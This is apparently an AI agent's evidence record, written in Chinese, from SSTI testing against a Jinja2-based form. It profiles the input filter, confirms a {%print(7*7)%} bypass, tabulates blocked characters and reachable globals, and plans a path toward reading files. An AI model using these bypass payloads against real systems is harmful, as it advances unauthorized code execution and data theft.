# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 过滤边界精确画像（子任务 1-2-3 最终结论）\n\n### 已确认的绕过路径\n- `{%print(7*7)%}` → HTTP 200, 输出 `\"loan_principal\": \"49\"` — **SSTI绕过确认**\n- `{%for i in 'ab'%}{%print(7*7)%}{%endfor%}` → HTTP 200, 输出 `\"4949\"` — 循环结构可用\n\n### 被拦截的字符/模式清单\n| 模式 | 判定方式 | 证据 |\n|------|----------|------|\n| `{{` | 400 \"forbidden characters\" | 全部 {{}} 探针 |\n| `}}` | 400 \"forbidden characters\" | 全部 {{}} 探针 |\n| `.` (dot) | 400 \"forbidden characters\" | `{%print(request.args)%}` `{%print(1.5)\\|int%}` |\n| `\\|` (pipe) | 400 \"forbidden characters\" | `{%print(1.5)\\|int%}` |\n| `[` `]` (brackets) | 400 \"forbidden characters\" | `{%print([1,2,3][0])%}` `{%print(lipsum['__globals__'])%}` |\n\n### 通过过滤的关键字/对象\n| 表达式 | 响应 | 含义 |\n|--------|------|------|\n| `{%print(7*7)%}` | 200, \"49\" | 表达式求值正常 |\n| `{%print('a')%}` | 400 \"not a number\" | 单引号/字符串字面量通过过滤 |\n| `{%print(request)%}` | 400 \"not a number\" | request 全局对象可访问 |\n| `{%print(config)%}` | 400 \"not a number\" | config 全局对象可访问 |\n| `{%print(open)%}` | 200, \"\" (空) | open 通过字符过滤但在模板上下文中 UNDEFINED |\n| `{%print(getattr(request,'path'))%}` | 500 | getattr 通过字符过滤但模板执行报错(sandbox限制?) |\n| `{%` / `%}` | 500 | 进入模板引擎(不完整语法报错) |\n\n### 6条绕过路径验证状态\n1. `{%` 独立 → PASS(进入模板) ✅\n2. `%}` 独立 → PASS(进入模板) ✅\n3. `{%print(7*7)%}` → **BYPASS CONFIRMED** (200, 49) ✅\n4. `{ {7*7} }` → 通过过滤但非有效Jinja2语法 ✅\n5. 双重URL编码 → 未测(路径3已成功,非必要) ⏭\n6. 数值前缀+模板 → 未测(路径3已成功,非必要) ⏭\n\n### 对子任务1-3的关键指导\n- 可用语法: `{%print(expr)%}`, `{%for%}...{%endfor%}`, `{%if%}...{%endif%}`, `{%set x=expr%}`\n- 不可用: 点号属性访问、方括号下标访问、管道过滤器\n- 替代方案: `getattr(obj,'attr')` 替代点号(但当前返回500需进一步调查原因)\n- `open` 在模板上下文中未定义,需通过其他路径获取文件读取能力(如 `lipsum.__globals__` 但括号被阻)","identifier":"filter_boundary_complete_profile","next_movements":[{"content":"过滤边界画像完成，绕过确认通过{%print(7*7)%}实现","id":"bypass_payload_construction","op":"done"}]}
```

